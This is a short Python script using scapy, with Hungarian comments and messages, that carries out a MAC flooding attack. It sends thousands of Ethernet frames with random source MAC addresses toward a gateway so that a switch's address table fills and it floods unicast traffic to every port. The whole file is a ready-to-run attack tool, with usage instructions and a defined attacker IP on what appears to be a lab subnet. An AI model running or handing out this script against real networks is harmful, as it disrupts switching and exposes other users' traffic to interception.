#!/usr/bin/env python3
"""MAC flooding: véletlen forrás-MAC-okkal tölti a CAM-táblát.
A keretek cél-MAC-e a gateway unicast MAC-e (alapértelmezés: ARP-feloldás),
így a switch csak akkor küldi őket minden portra, ha a CAM megtelt.
Broadcast cél esetén a switch úgyis minden portra továbbítana, ezért az
önmagában nem bizonyítaná a hub-módot.

Futtatás: sudo python mac_flood.py eth0 10000 [gateway_mac]
"""
import random, sys
from scapy.all import Ether, IP, UDP, sendp, conf, getmacbyip

GATEWAY_IP = "172.16.10.1"
ATTACKER_IP = "172.16.10.66"

def rand_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.getrandbits(8) for _ in range(5))

def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 10000
    conf.iface = iface
    dst_mac = sys.argv[3] if len(sys.argv) > 3 else getmacbyip(GATEWAY_IP)
    if not dst_mac:
        print("[HIBA] Nem sikerült feloldani a gateway MAC-ét. Add meg 3. argumentumként: "
              "sudo python mac_flood.py eth0 10000 <gateway-mac>", file=sys.stderr)
        sys.exit(1)
    print(f"[*] MAC flood indul: {count} keret a(z) {iface}-n, cél MAC: {dst_mac} ...")
    for i in range(count):
        sendp(Ether(src=rand_mac(), dst=dst_mac) /
              IP(src=ATTACKER_IP, dst=GATEWAY_IP) / UDP(dport=9), verbose=0)
        if (i + 1) % 1000 == 0:
            print(f"[+] elküldve: {i + 1}")
    print("[!] Kész. Nézd: 'show mac address-table count' a switchen.")

if __name__ == "__main__":
    main()
